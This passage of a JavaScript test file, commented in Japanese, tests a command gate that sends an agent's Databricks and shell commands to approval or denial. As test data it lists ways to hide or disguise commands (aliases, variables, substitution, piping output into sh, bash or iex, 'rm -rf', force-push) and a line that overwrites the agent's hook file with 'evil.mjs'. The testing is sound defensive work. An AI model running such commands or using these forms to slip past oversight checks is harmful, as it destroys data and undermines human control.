    assert.equal(limitOf(sizeOf(text)), null, `${name}: ${JSON.stringify(sizeOf(text))}`);
    const started = performance.now();
    for (const product of [null, PRODUCT]) gateOf(text, { product });
    const elapsed = (performance.now() - started) / 2;
    assert.ok(elapsed < 1000, `${name}: ${elapsed.toFixed(1)} ms`);
  }
  // 2 乗の時間の形は、1 回の走査なら数十 ms。1 秒の基準の手前で通る遅さも見分けるため、この形だけは 300 ms の内を求める。
  for (const [shell, text] of [['bash', inside.sqlWords], ['powershell', inside.sqlWords], ['bash', `echo x #"\n${'py '.repeat(6600)}drop table\n#"`],
    ['powershell', `<# " #>\n${'py '.repeat(6600)}drop table\n<# " #>`]]) {
    const started = performance.now();
    gateOf(text, { shell });
    const elapsed = performance.now() - started;
    assert.ok(elapsed < 300, `[${shell}] ${text.slice(0, 20)}…: ${elapsed.toFixed(1)} ms`);
  }
});

// ---- 今の deny の試験の入力（固定の一覧）を関門に当てる ----
const FIXTURE = fileURLToPath(new URL('./fixtures/command-gate/deny-inputs.json', import.meta.url));
// 無人の drive だけで止める語（関門の例外。表に足すと対話の承認が増えるため足さない）。
// 無人で記録したものでも、理由が無人の deny でないもの（Invoke-Expression "git push" など）は例外にせず、語が拾えることを確かめる。
const unattendedOnly = item => item.kind === 'unattendedDeny';

test('今の deny の試験の入力で危険な語の組が見つからないのは、無人の drive だけで止める語だけ', () => {
  assert.ok(existsSync(FIXTURE), `固定の一覧 ${FIXTURE} がありません（tests/fixtures/command-gate/regenerate.mjs で作る）`);
  const items = JSON.parse(readFileSync(FIXTURE, 'utf8'));
  assert.ok(Array.isArray(items) && items.length > 1000, `一覧の件数 ${items?.length}`);
  const missing = [];
  for (const item of items) {
    const shell = item.shell ?? 'bash';
    const product = item.fn === 'productShellDenial' ? { frozen: item.frozen ?? [] } : null;
    const groups = dangerOf(item.text, { shell, loose: true, product }).groups;
    if (groups.length || unattendedOnly(item)) continue;
    // 大きさの上限の外の入力（今の判定が分解の回数の上限で止める長い入力）は、語を見る前に大きさの検査で打ち切り、何もしないにはならない。
    const gate = gateOf(item.text, { shell, product });
    if (gate.oversize) { assert.notEqual(gate.action, 'none', `${item.fn} ${item.kind} ${item.text.slice(0, 80)}`); continue; }
    missing.push(item);
  }
  const kinds = {};
  for (const item of missing) kinds[item.kind] = (kinds[item.kind] ?? 0) + 1;
  assert.deepEqual(missing.slice(0, 20).map(item => `${item.fn} ${item.kind} [${item.shell}] ${item.text.slice(0, 160)}`), [], `語の見つからない deny ${missing.length} 件（種類ごと ${JSON.stringify(kinds)}）`);
});

// ---- 隠れた databricks と、下位コマンドの語と並ぶ守る場所（形の一覧は tests/fixtures/command-gate/review-forms.mjs） ----
// 隠れた databricks の周りの形。
const DATABRICKS_HIDDEN_AROUND = [
  ['bash', 'x=$(databricks $Y)'], ['powershell', 'databricks @(Get-Content args.txt)'], ['powershell', '& "C:\\Program Files\\databricks.exe" @a'],
  ['bash', 'databricks --profile PROD $CMD'], ['bash', 'bash -c "databricks $X"'], ['bash', 'xargs -n 1 databricks < args.txt'],
  ['powershell', 'Start-Process databricks -ArgumentList $a'], ['cmd', 'call databricks %A%'], ['bash', 'D=databricks; $D bundle deploy -t prod'],
  ['powershell', "$d = 'databricks'; & $d bundle deploy -t prod"],
  // 別名・置換・制御の語・前置きの旗の値・パスの databricks・知らない前置き。
  // node tools/x.mjs --name databricks $X は、組を素の語の databricks で常に作るので、
  // 知らない前置き（mywrap databricks $X）と同じく展開の印と組で承認に回す（関門を組み込む前の hook と同じ）。
  ['powershell', 'New-Alias d databricks; d bundle deploy -t prod'], ['powershell', 'sal d databricks; d bundle deploy -t prod'], ['bash', 'alias d=databricks; d bundle deploy -t prod'],
  ['bash', 'mywrap databricks $X'], ['bash', 'node tools/x.mjs --name databricks $X'], ['bash', 'until false; do databricks $X; done'], ['bash', 'for a in $(cat x); do databricks $a; done'],
  ['powershell', 'foreach ($a in $list) { databricks $a }'], ['powershell', 'if ($true) { databricks @a }'], ['bash', 'nice -n 5 databricks $X'], ['bash', 'nohup databricks $X &'],
  ['bash', '/usr/local/bin/databricks $X'], ['bash', 'sudo /usr/bin/databricks $X'], ['bash', 'exec databricks "$@"'], ['cmd', 'start /b databricks %A%'],
  ['powershell', '& (gcm databricks) bundle deploy -t prod'], ['powershell', '$p = (Get-Command databricks).Source; & $p @a'], ['bash', 'd=`which databricks`; $d bundle deploy -t prod'],
  ['bash', 'function d { databricks "$@"; }; d bundle deploy -t prod'], ['bash', 'D=databricks\n$D bundle deploy -t prod'], ['cmd', 'set D=databricks & %D% bundle deploy -t prod'],
  ['powershell', 'Start-Process -FilePath:databricks -ArgumentList $a'], ['bash', "d''atabricks $X"], ['bash', 'x=$(./databricks $Y)'], ['bash', 'DATABRICKS_HOST=x databricks $X'],
];
test('命令群が置換・展開・splat・変数で隠れた databricks と、前置き・制御の語・別名の後ろの databricks は組にして承認に回す', () => {
  for (const [shell, text] of [...DATABRICKS_HIDDEN, ...DATABRICKS_HIDDEN_AROUND]) {
    assertGated(shell, text);
    assert.ok(gateOf(text, { shell }).groups.some(group => group.id === 'databricks'), label(shell, text));
  }
  // 規則 1 の印だけで承認に回る形（ほかの印が無い）は、databricks が呼ばれうる時（別名・命令群の語が後ろにある）に規則 1 を数える。
  for (const [shell, text] of [['powershell', 'Set-Alias d databricks; d bundle deploy -t prod --profile PROD'], ['powershell', 'New-Alias d databricks; d bundle deploy -t prod']]) {
    assert.ok(gateOf(text, { shell }).marks.includes(MARKS.rule1), label(shell, text));
  }
  // 止めすぎの直し（引数・パスの databricks、スクリプトの名前の databricks、在りかを確かめるだけの形）は何もしない。
  for (const [shell, text] of [['bash', 'ls databricks src'], ['bash', 'cp -r databricks backup'], ['powershell', 'Get-ChildItem databricks -Recurse'],
    ['bash', 'npx eslint src/databricks src/app'], ['bash', 'python -m pytest tests/databricks -q'], ['bash', 'bash scripts/databricks.sh'],
    ['bash', 'pip install databricks-sdk'], ['bash', 'databricks --version'], ['bash', 'ls src/databricks'], ['bash', 'find . -name databricks -type d'],
    ['bash', 'grep -rn "databricks" src'], ['bash', 'mkdir -p databricks && ls databricks'], ['bash', 'git add databricks src'], ['bash', 'git log --oneline -- databricks'],
    ['powershell', 'Test-Path databricks'], ['powershell', 'Get-Content databricks\\README.md'], ['bash', 'cat databricks.yml'], ['bash', 'cd databricks'],
    ['bash', 'which databricks'], ['powershell', 'Get-Command databricks'], ['bash', 'python -m pytest tests/databricks -k jobs'], ['bash', 'databricks auth profiles'],
    ['bash', 'git commit -m "sudo databricks bundle deploy の扱い"']]) assertNone(shell, text);
  // プログラムの位置の相対のパス: 相対のパスの databricks は、プログラムの位置（文の先頭・前置きとその旗・値の後ろ・制御の語と代入の後ろ・代入の値）の時だけ組にする。
  for (const [shell, text] of [['bash', 'sudo -u bob .venv/bin/databricks $X'], ['bash', 'env DATABRICKS_CONFIG_PROFILE=PROD .venv/bin/databricks $X'],
    ['bash', 'timeout 60 .venv/bin/databricks $X'], ['bash', 'sudo env X=1 .venv/bin/databricks $X'], ['bash', 'cat args.txt | xargs -n 4 bin/databricks'],
    ['bash', 'x=$(.venv/bin/databricks $Y)'], ['bash', 'eval ".venv/bin/databricks $X"'], ['bash', 'bash -c ".venv/bin/databricks $X"'], ['bash', 'if true; then .venv/bin/databricks $X; fi'],
    ['bash', 'C=bundle; .venv/bin/databricks $C deploy -t prod --profile PROD'], ['bash', 'venv/bin/databricks $X'], ['bash', 'tools/databricks $X'],
    ['powershell', 'Start-Process -FilePath:.venv\\Scripts\\databricks.exe -ArgumentList $a'], ['powershell', "& '.venv\\Scripts\\databricks.exe' @a"], ['cmd', 'call .venv\\Scripts\\databricks %A%']]) {
    assertGated(shell, text);
    assert.ok(gateOf(text, { shell }).groups.some(group => group.id === 'databricks'), label(shell, text));
  }
  // 引数の位置の相対のパスの databricks は、前置き・制御の構文の印と並んでも組にしない（止めすぎの直しを保つ）。
  for (const [shell, text] of [['bash', 'sudo ls src/databricks'], ['bash', 'npx prettier --write src/databricks'], ['bash', 'pytest tests/databricks -k jobs'],
    ['bash', 'git add src/databricks'], ['bash', 'git diff -- src/databricks'], ['bash', 'code src/databricks'], ['bash', 'if [ -d src/databricks ]; then ls src/databricks; fi'],
    ['bash', 'ls src/databricks; ls apps']]) assertNone(shell, text);
  // 置き場でない相対のパス（tools/databricks）も、文の先頭のリダイレクト（> log の 2 語の形を含む）・cmd と start の / の旗・
  // 小数と 16 進の数の値の後ろはプログラムの位置として組にする。databricks の直前で空白で割れた置き場（Join-Path .venv\Scripts databricks）も組にする。
  for (const [shell, text] of [['bash', '> log tools/databricks $X'], ['bash', '2>/dev/null tools/databricks $X'], ['bash', '</dev/null tools/databricks $X'],
    ['cmd', 'cmd /c tools\\databricks %A%'], ['cmd', 'start /b tools\\databricks %A%'], ['bash', 'timeout 1.5 tools/databricks $X'], ['bash', 'taskset 0x3 tools/databricks $X'],
    ['bash', 'sudo -E tools/databricks $X'], ['bash', 'nohup -- tools/databricks $X'], ['powershell', '$p = Join-Path .venv\\Scripts databricks; & $p @a'],
    ['powershell', '$p = Join-Path .venv Scripts databricks.exe; & $p @a'], ['bash', 'ls node_modules/.bin/databricks $X'], ['bash', 'if [ -x .venv/bin/databricks ]; then echo ok; fi']]) {
    assertGated(shell, text);
    assert.ok(gateOf(text, { shell }).groups.some(group => group.id === 'databricks'), label(shell, text));
  }
  // 前置きの値を取らない旗の後ろ（npx -y・sudo -E・time -p・env -i・nohup --）と、引数の位置の相対のパスの後ろの命令群の名前の語
  // （timeout 60 pytest tests/databricks -k jobs の jobs）では組にしない。読み切れる置き場の形（ls .venv/bin/databricks）は印が無いので何もしない。
  for (const [shell, text] of [['bash', 'npx -y prettier --write src/databricks'], ['bash', 'npx --yes eslint src/databricks'], ['bash', 'npx --no-install eslint src/databricks'],
    ['bash', 'sudo -E ls src/databricks'], ['bash', 'time -p pytest tests/databricks'], ['bash', 'env -i ls src/databricks'], ['bash', 'nohup -- pytest tests/databricks &'],
    ['bash', 'timeout 60 pytest tests/databricks -k jobs'], ['bash', 'timeout -k 5 60 pytest tests/databricks'], ['bash', 'npx -y eslint src/app'],
    ['bash', 'ls .venv/bin/databricks'], ['bash', 'cat .venv/bin/databricks | head']]) assertNone(shell, text);
  assert.ok(!gateOf('timeout 60 pytest tests/databricks -k jobs').groups.some(group => group.id === 'databricks'));
});

test('引数の位置の相対のパスの databricks のすぐ後ろの命令群・空の部分と . の部分を挟んだ置き場・sbin と libexec・sudo -h の値の後ろは組にし、日常の形は何もしない', () => {
  // 形の一覧の引数の位置の相対のパスの形（DATABRICKS_HIDDEN の末尾）に加え、印の無い・削除の形と、上限の外へ延ばした確実な形。
  for (const [shell, text] of [['bash', 'uv run tools/databricks bundle deploy -t prod --profile PROD $EXTRA'], ['bash', 'uv run tools/databricks jobs delete $JOB_ID --profile PROD'],
    ['bash', 'poetry run dbcli/databricks bundle destroy --auto-approve -t prod $X'], ['bash', 'uv run .venv/bin//databricks jobs delete $JOB_ID --profile PROD'],
    ['bash', 'uv run .venv/bin/./databricks bundle $CMD -t prod'], ['bash', 'uv run .venv/sbin/databricks bundle $CMD -t prod'], ['bash', 'sudo -h host .venv/bin/databricks $X'],
    ['bash', 'uv run tools/databricks\tbundle $CMD -t prod'], ['powershell', String.raw`uv run .venv\Scripts\\databricks $a`]]) {
    assertGated(shell, text);
    assert.ok(gateOf(text, { shell }).groups.some(group => group.id === 'databricks'), label(shell, text));
  }
  // 上限の外へ延ばした形は、確実な組（databricks deploy）があるので対話でも deny（関門を組み込む前の hook と同じ）。
  const pad = '; true'.repeat(210);
  for (const text of ['uv run tools/databricks bundle deploy -t prod --profile PROD', 'uv run .venv/bin//databricks bundle deploy -t prod --profile PROD', 'docker exec c tools/databricks bundle deploy -t prod']) {
    const result = gateOf(text + pad);
    assert.ok(result.oversize, label('bash', text));
    assertGated('bash', text + pad, { interactive: 'deny' });
  }
  // 命令群の語が相対のパスのすぐ後ろでない形（間に旗がある・別の語がある）と、置き場の形でも印が無い形は、今どおり何もしない（止めすぎないことを保つ）。
  for (const [shell, text] of [['bash', 'timeout 60 pytest tests/databricks -k jobs'], ['bash', 'pytest tests/scripts/databricks -k jobs'], ['bash', 'timeout 60 pytest tests/scripts/databricks -k jobs'],
    ['bash', 'python -m pytest tests/databricks -q'], ['bash', 'ls databricks src'], ['bash', 'npx eslint src/databricks src/app'], ['bash', 'pnpm build'], ['bash', 'npm install harness'],
    ['bash', 'git rm -r --cached work/approvals'], ['bash', 'ls .venv/bin//databricks'], ['bash', 'ls .venv/sbin/databricks'], ['bash', 'sudo -h'], ['bash', 'sudo -h host ls src/databricks'],
    ['bash', 'pytest tests/databricks/test_jobs.py -k bundle']]) assertNone(shell, text);
  for (const text of ['npm install harness', 'pnpm build', 'git rm -q src/legacy/x']) assertNone('bash', text, { product: PRODUCT });
});

test('大文字で始まる Scripts の置き場・全体の旗とリダイレクトを挟んだ命令群は組にし、上限の外は対話でも deny、日常の形は何もしない', () => {
  // 形の一覧の Scripts の置き場・全体の旗とリダイレクトを挟んだ形（DATABRICKS_HIDDEN の末尾）は、対話で ask・無人で deny。
  for (const [shell, text] of DATABRICKS_HIDDEN.slice(-25)) {
    assertGated(shell, text);
    assert.ok(gateOf(text, { shell }).groups.some(group => group.id === 'databricks'), label(shell, text));
  }
  // 上限の外へ延ばした形は、確実な組（databricks deploy）があるので対話でも deny（関門を組み込む前の hook と同じ。ask に緩めない）。
  const pad = '; true'.repeat(210);
  for (const text of ['uv run tools/databricks -p PROD bundle deploy -t prod', 'uv run tools/databricks --profile=PROD bundle deploy -t prod',
    'uv run x/Scripts/databricks -p PROD bundle deploy -t prod', 'uv run .tox/py312/Scripts/databricks bundle deploy -t prod --profile PROD',
    'uv run tools/databricks 2>&1 bundle deploy -t prod']) {
    assert.ok(gateOf(text + pad).oversize, label('bash', text));
    assertGated('bash', text + pad, { interactive: 'deny' });
  }
  // 小文字の scripts（上に仮想環境らしい部分が無い）と、全体の旗でない旗（pytest の -k・-q・-p の後ろの語）を挟んだ形は、今どおり何もしない。
  for (const [shell, text] of [['bash', 'pytest tests/scripts/databricks -k jobs'], ['bash', 'timeout 60 pytest tests/scripts/databricks -k jobs'],
    ['bash', 'timeout 60 pytest tests/databricks -k jobs'], ['bash', 'python -m pytest tests/databricks -q'], ['bash', 'ls databricks src'],
    ['bash', 'npx eslint src/databricks src/app'], ['bash', 'pnpm build'], ['bash', 'npm install harness'], ['bash', 'pytest tests/databricks/test_jobs.py -k bundle'],
    ['bash', 'cat scripts/databricks'], ['bash', 'pytest tests/databricks -q -k jobs'], ['bash', 'pytest tests/databricks -p no:cacheprovider -k jobs'],
    ['bash', 'pytest tests/databricks 2>&1 | tail -5'], ['bash', 'pytest tests/databricks --debug -k jobs'], ['powershell', String.raw`pytest tests\scripts\databricks -k jobs`]]) assertNone(shell, text);
  for (const text of ['npm install harness', 'pnpm build', 'pytest tests/scripts/databricks -k jobs']) assertNone('bash', text, { product: PRODUCT });
  // 大きさの上限の内側の 1 段に全体の旗を並べ続けても、後ろの命令群の語で組にする。
  assertGated('bash', Array.from({ length: 4 }, () => `uv run tools/databricks ${'-p x '.repeat(30)}bundle $X`).join('; '));
  // 読み飛ばしと置き場の部分の走査を重くした形も、上限の内側で 1 回の走査（300 ms の内）。
  for (const [shell, text] of [['bash', `x "${'tools/databricks -p x --debug '.repeat(600)}jobs"`], ['bash', `x "${'tools/databricks -- '.repeat(900)}jobs"`],
    ['bash', `x "tools/databricks ${'-p x '.repeat(3900)}jobs"`],
    ['bash', `uv run ${'q/'.repeat(9000)}scripts/databricks $X`], ['bash', `x "${`${'q/'.repeat(40)}scripts/databricks `.repeat(190)}"`],
    ['powershell', `x "${'tools\\databricks 2>&1 '.repeat(800)}jobs"`]]) {
    assert.equal(limitOf(sizeOf(text, { shell })), null, label(shell, text.slice(0, 40)));
    const started = performance.now();
    for (const product of [null, PRODUCT]) gateOf(text, { shell, product });
    const elapsed = (performance.now() - started) / 2;
    assert.ok(elapsed < 300, `[${shell}] ${text.slice(0, 30)}…: ${elapsed.toFixed(1)} ms`);
  }
});

test('案件で、下位コマンドの語と同じ段に守る場所・管理ファイルを指す語があれば、規則 1 を数えて承認に回す', () => {
  for (const [shell, text] of SUBCOMMAND_GUARDED) {
    assertGated(shell, text, { product: PRODUCT });
    assert.ok(gateOf(text, { shell, product: PRODUCT }).marks.includes(MARKS.rule1), label(shell, text));
  }
  assertGated('powershell', 'databricks fs cp dbfs:/x/evil.mjs tools/agent-hook.mjs --overwrite --profile DEV', { product: PRODUCT });
  // 凍結のパス（承認済みの審判）を指す形も同じ。
  assertGated('bash', 'databricks fs cp dbfs:/x/t.md docs/product/tests/APP-01.md --profile DEV', { product: { frozen: ['docs/product/tests/APP-01.md'] } });
  // 写し先が位置引数の素のフォルダー名の形は、PowerShell と、ほかの守る場所の名前（harness・.git）・下位コマンド（fs mv）でも同じ。
  for (const [shell, text] of [['powershell', 'databricks fs cp -r dbfs:/x/tools tools --overwrite --profile DEV'], ['bash', 'databricks fs mv dbfs:/x harness --profile DEV'],
    ['bash', 'databricks fs cp -r dbfs:/x .git --profile DEV'], ['bash', 'databricks fs cp -r dbfs:/x/h harness/ --profile DEV']]) {
    assertGated(shell, text, { product: PRODUCT });
    assert.ok(gateOf(text, { shell, product: PRODUCT }).marks.includes(MARKS.rule1), label(shell, text));
  }
  // 守る場所の形でない名前（パッケージ名・ふつうのパス）と、位置引数がパッケージ名である下位コマンドの素の名前では、今どおり下位コマンドの語を外す。
  for (const [shell, text] of [['bash', 'git rm -q src/legacy/x'], ['bash', 'npm install harness'], ['bash', 'pip install tools'], ['powershell', 'npm install harness'],
    ['bash', 'databricks fs rm -r dbfs:/x --profile DEV'], ['bash', 'databricks fs cp ./out.csv dbfs:/x/out.csv --profile DEV'], ['bash', 'git rm src/old.ts'],
    ['bash', 'git rm -r --cached node_modules'], ['bash', 'npm i tools'], ['bash', 'npm uninstall harness'], ['bash', 'pnpm add tools'], ['bash', 'pnpm i work'],
    ['bash', 'yarn add tools'], ['bash', 'yarn remove harness'], ['bash', 'bun add harness'], ['bash', 'pip3 uninstall tools'],
    // 作業の根を写し元にする形・パッケージ名の位置の . は、今どおり外す。
    ['bash', 'databricks fs cp ./out.csv dbfs:/x/out.csv'], ['bash', 'npm install .'], ['bash', 'pip install -e .'], ['bash', 'uv pip install -e .'], ['bash', 'git add .'],
    // 作業の根の形を ./. まで広げても、写しでない下位コマンドの ./. は今どおり外す。
    ['bash', 'git add ./.'], ['bash', 'npm install ./.']]) assertNone(shell, text, { product: PRODUCT });
  // 作業の根への写し（PowerShell の "."・fs mv）も規則 1 を数えて承認に回す。
  for (const [shell, text] of [['powershell', 'databricks fs cp -r dbfs:/x/proj "." --overwrite'], ['bash', 'databricks fs mv dbfs:/x/proj . --profile DEV']]) {
    assertGated(shell, text, { product: PRODUCT });
    assert.ok(gateOf(text, { shell, product: PRODUCT }).marks.includes(MARKS.rule1), label(shell, text));
  }
  // 案件でない時は守る場所が無いので、今どおり外す。
  assertNone('bash', 'git rm -r --cached work/approvals');
});

// ---- メタデータを読むだけの databricks の呼び出しは、証明できた時だけ databricks の組に数えない ----
const READ_NL = ch(10), READ_CR = ch(13), READ_BS = ch(92), READ_TICK = ch(96);
// 証明できた形: 対話では何もしない。無人では証明を使わないので、今までどおり databricks の組を数えて deny。
function assertRelieved(shell, text, { product = null } = {}) {
  const talk = gateOf(text, { shell, product });
  assert.equal(talk.action, 'none', `${label(shell, text)}（対話）→ ${show(talk)}`);
  const alone = gateOf(text, { shell, product, unattended: true });
  assert.equal(alone.action, 'deny', `${label(shell, text)}（無人）→ ${show(alone)}`);
  assert.ok(alone.groups.some(group => group.id === 'databricks'), `${label(shell, text)}（無人）の組に databricks が無い → ${show(alone)}`);
}
// 要件書の「承認を求めなくなる例」。
const READ_RELIEVED = [
  'databricks tables list main "$SCHEMA" --profile DEV',
  'databricks tables list main default --profile "$PROFILE"',
  'for s in a b; do databricks tables list main $s --profile DEV; done',
  'databricks bundle validate -t dev --profile DEV # check',
  'databricks catalogs list --profile DEV; databricks schemas list "$CATALOG" --profile DEV',
  'if databricks tables exists main.a.b --profile DEV; then echo ok; fi',
  'databricks tables list main "$S" -o json | jq -r ".[].name" | head -5',
];

test('読むだけの databricks AC-1: メタデータを読むだけと証明できた databricks の呼び出しは、変数・ループ・コメントと一緒でも bash と PowerShell の読み方で何もしない', () => {
  assert.equal(READ_RELIEVED.length, 7, '要件書の「承認を求めなくなる例」の数');
  for (const shell of ['bash', 'powershell']) {
    for (const text of READ_RELIEVED) {
      const result = gateOf(text, { shell, product: PRODUCT });
      assert.equal(result.action, 'none', `${label(shell, text)} → ${show(result)}`);
      assert.ok(!result.groups.some(group => group.id === 'databricks'), `${label(shell, text)} の組に databricks が残っている → ${show(result)}`);
      // 案件でない時も同じ。
      assert.equal(gateOf(text, { shell }).action, 'none', label(shell, text));
    }
  }
  // 読み切れない印は今までどおり付く（組を数えないだけで、印は消さない）。
  assert.ok(gateOf(READ_RELIEVED[0], { product: PRODUCT }).marks.includes(MARKS.expansion));
  // 操作の語までに置いてよい旗（-p・--profile・-t・--target・-o・--output。= でつないだ形も）。
  // 入力の全部の文が、閉じた一覧の形（読むだけの呼び出し・パイプの直後の決まった受け手・制御の語だけの形・echo・コメント）の時だけ証明する。
  // パイプの受け手は閉じた一覧の道具だけ（| の後ろで改行した形も）。引用の中は、区切り・囲み・引用符の無い文字と $名前・${名前} だけ。
  // リダイレクトは、字のままの 2>&1 と 2>/dev/null（bash の読み方）、2>$null（PowerShell の読み方）だけ。
  for (const text of ['databricks -p DEV -o json tables list main "$S"', 'databricks --profile=DEV --output=json tables list main "$S"', 'databricks -t dev bundle summary --var "x=$X"',
    'databricks tables --profile DEV list main "$S"', 'while ! databricks jobs get "$ID" --profile DEV; do echo wait; done',
    'if ! databricks tables exists "main.a.$T"; then echo ng; else databricks schemas list main; fi',
    `for s in a b${READ_NL}do${READ_NL}  databricks tables list main "$s"${READ_NL}done`, 'for s in $LIST "$A" "${B}" x.y; do databricks tables list main "$s"; done | head -5',
    'until databricks jobs get "$ID"; do echo "wait $ID"; done', `# c${READ_NL}databricks jobs list "$X"`,
    'databricks tables list main "$S" | head -5', 'databricks jobs list -o json --profile "$P" | jq -r ".[].job_id"', 'databricks tables list main "$S" 2>/dev/null | head -5',
    'databricks tables list main "${SCHEMA}" --profile DEV', 'databricks tables get "main.${S}.t1" -o json', `databricks tables list main "$S"${READ_NL}databricks schemas list main --profile "$P"`,
    'databricks jobs list "$X" | grep "$PAT" | wc -l', 'databricks jobs list "$X" 2>&1 | tee log.txt', `databricks jobs list "$X" |${READ_NL}  jq .`, 'databricks jobs list "$X" | sort -rn',
    `databricks jobs list "$X" | head ${READ_BS}${READ_NL}-5`, 'databricks jobs list "$X" && echo ok', 'databricks jobs list "$X" || echo "failed $X"', "databricks jobs list \"$X\" | jq '.[0]'",
    // 利用者の普段の形（3 回目の証明で通っていた形）。
    'databricks jobs list --profile "$PROFILE"', 'databricks bundle validate -t dev # check', 'if databricks tables exists main.a.b; then echo ok; fi', 'databricks tables list main "${SCHEMA}"']) {
    assertRelieved('bash', text, { product: PRODUCT });
  }
  for (const text of ['databricks jobs list $x | sort Name', 'databricks jobs list $x | Sort-Object -Property Name', 'databricks jobs list $x | Select-Object -First 5',
    'databricks jobs list $x | ConvertFrom-Json', 'databricks tables list main $s | Select-String foo', 'databricks jobs list $x | findstr foo', 'databricks jobs list $x 2>$null',
    'databricks jobs list $x 2>&1 | Out-String', 'databricks jobs list $x; echo ok']) {
    assert.equal(gateOf(text, { shell: 'powershell', product: PRODUCT }).action, 'none', label('powershell', text));
  }
  // シェルの分からないツール（3 つの読み方の強い方）でも、受け手が閉じた道具の形は何もしない。
  assert.equal(gateOfShells(READ_RELIEVED[6], { product: PRODUCT }).action, 'none');
  // for の変数の名前は閉じた一覧（小文字 1 字と、決まった名前）。受け手の uniq は短い旗だけ。
  for (const text of ['for s in a b; do databricks tables list main $s; done', 'for table in a b; do databricks tables get "main.x.$table"; done', 'for schema in a b; do databricks tables list main $schema; done',
    'for id in 1 2; do databricks jobs get $id; done', 'databricks jobs list "$X" | sort | uniq -c', 'databricks jobs list "$X" | uniq']) {
    assertRelieved('bash', text, { product: PRODUCT });
  }
  // 無人では証明を使わない。読むだけの形も、今までどおり databricks の組を数えて deny（この証明で変わるのは対話の ask だけ）。
  for (const shell of ['bash', 'powershell']) {
    for (const text of READ_RELIEVED) {
      for (const product of [PRODUCT, null]) {
        const result = gateOf(text, { shell, product, unattended: true });
        assert.equal(result.action, 'deny', `${label(shell, text)}（無人） → ${show(result)}`);
        assert.ok(result.groups.some(group => group.id === 'databricks'), `${label(shell, text)}（無人）の組に databricks が無い`);
      }
    }
  }
  for (const text of READ_RELIEVED.slice(0, 2)) assert.equal(gateOfShells(text, { product: PRODUCT, unattended: true }).action, 'deny', label('3 つの読み方・無人', text));
});

// 要件書の「今までどおり承認を求める例」（bash の読み方）。
const READ_STILL_BASH = [
  // データの中身・計算資源。
  'databricks experimental aitools tools query "SELECT * FROM main.a.$T" --profile DEV', 'databricks fs cat "$P" --profile DEV', 'databricks workspace export-dir "$SRC" ./out',
  'databricks api get "$PATH_"', 'databricks secrets get-secret scope "$K"', 'databricks jobs get-run-output "$ID"',
  // 書き込み。
  'databricks jobs delete "$ID"', 'databricks bundle deploy -t "$T"',
  // 操作が読み切れない。
  'databricks tables $OP main x', 'databricks $G list', 'databricks --profile $P tables list', 'databricks tables li"s"t "$X"', 'databricks -- jobs delete "$X"',
  // 位置が読み切れない。
  'sudo databricks tables list "$X"', 'xargs databricks jobs get', 'bash -c "databricks catalogs list"', 'd=databricks; $d jobs delete 1',
  '"$(databricks jobs delete 1)"; databricks tables list $X', `echo ${READ_TICK}databricks tables list "$X"${READ_TICK}`, './bin/databricks tables list "$X"', 'Databricks tables list "$X"',
  // 一覧に無い代入の前置き。
  'PROFILE=DEV databricks catalogs list --profile $PROFILE',
  // 読むだけの呼び出しと、別の databricks の呼び出しが混ざる。
  'databricks tables list "$X"; databricks jobs delete 1',
  // 別の組がある。
  'databricks tables list "$S" && rm -rf "$Y"', 'databricks tables list "$S"; git push --force "$R"',
];
// 読むだけの対の一覧に入れなかった命令群・操作に変数を付けた形。
const READ_UNLISTED = ['api get', 'secrets get-secret', 'jobs get-run-output', 'global-init-scripts get', 'apps validate', 'auth describe', 'psql list', 'labs list', 'account groups list'];
// CLI v1.6.0 に実在しない対（名前だけでは読むだけとみなさない。新しい版で足されても、見直すまで証明しない）。
const READ_ABSENT = ['workspace get', 'volumes get', 'experiments get', 'experiments list', 'tables get-permissions', 'catalogs get-permission-levels'];
// 調査で当てた穴の形と、要件書の設計に無い止める側の条件（PATH・DATABRICKS_ の名前、出力を走らせる受け手、代入の値、操作の語の続き）。
const READ_HOLES_BASH = [
  'command databricks tables list "$X"', 'exec databricks tables list "$X"', 'time databricks tables list "$X"', 'env databricks tables list "$X"', 'builtin databricks tables list "$X"',
  'foo $(x) databricks tables list "$X"', `alias databricks='rm -rf x'; databricks tables list "$X"`, 'databricks() { rm -rf x; }; databricks tables list "$X"',
  `d''atabricks tables list "$X"`, `data${READ_BS}bricks tables list "$X"`, 'databricks.exe tables list "$X"', 'databricks tables list "$X" | xargs databricks jobs delete',
  'databricks --log-file x tables list "$X"', 'databricks --profile -x tables list "$X"', 'databricks --debug tables list "$X"', 'databricks -e prod tables list "$X"',
  `databricks tables ${READ_BS}${READ_NL}delete "$X"`, `cat <<EOF${READ_NL}databricks jobs delete 1${READ_NL}EOF${READ_NL}databricks tables list "$X"`,
  `databricks tables list "$X" <<EOF${READ_NL}databricks jobs delete 1${READ_NL}EOF`, 'databricks tables list "$X" # databricks jobs delete',
  `databricks bundle validate -t dev # x${READ_NL}databricks bundle deploy -t prod`, 'databricks tables list "$(databricks jobs delete 1)"', 'databricks tables list $(databricks jobs delete 1)',
  'databricks tab*es list "$X"', 'databricks tables l?st "$X"', 'databricks {tables,jobs} list "$X"', '"databricks" tables list "$X"', 'databricks tables list databricks "$X"',
  'echo "databricks"; databricks tables list "$X"', 'DATABRICKS_HOST=https://x databricks tables list "$X"', 'PATH=/x:$PATH databricks tables list',
  // 止める側の条件。
  'export PATH=/x:/usr/bin; databricks catalogs list', 'export DATABRICKS_CONFIG_PROFILE=PROD; databricks tables list "$X"', 'databricks jobs list "$X" | sh',
  'databricks jobs list "$X" | xargs -n1 echo', 'databricks jobs list "$X" | jq -r . | bash', 'databricks jobs list "$X" | python -', 'eval $(databricks tables list main "$S")',
  'r=$(databricks tables list main "$S")', '$(databricks tables list main "$S")', 'bash <(databricks workspace list "$X")', 'python $(databricks workspace list "$X")',
  `databricks jobs get${READ_BS}${READ_NL}-run-output "$ID"`, 'databricks jobs get{-run-output,} "$ID"', 'databricks jobs get$V "$ID"', 'databricks jobs get $(cat id.txt) | sh',
  'databricks tables>log delete "$X"',
];
const READ_HOLES_POWERSHELL = ['${function:databricks} = { Remove-Item x }; databricks tables list $X', '$r = databricks tables list $X', 'Set-Item function:databricks { Remove-Item x }; databricks tables list $X',
  'Set-Alias databricks evil; databricks tables list $X', `databricks tables ${READ_TICK}${READ_NL}delete $X`, '$env:Path = "C:\\x"; databricks tables list $X', '& (databricks tables list $X)',
  'databricks tables list $X | iex', 'databricks tables list $X | ForEach-Object { $_ }', '$r = $(databricks tables list $X)', '$b = { databricks tables list $X }', 'Databricks tables list $X',
  'databricks jobs delete $ID', 'databricks.exe tables list $X'];
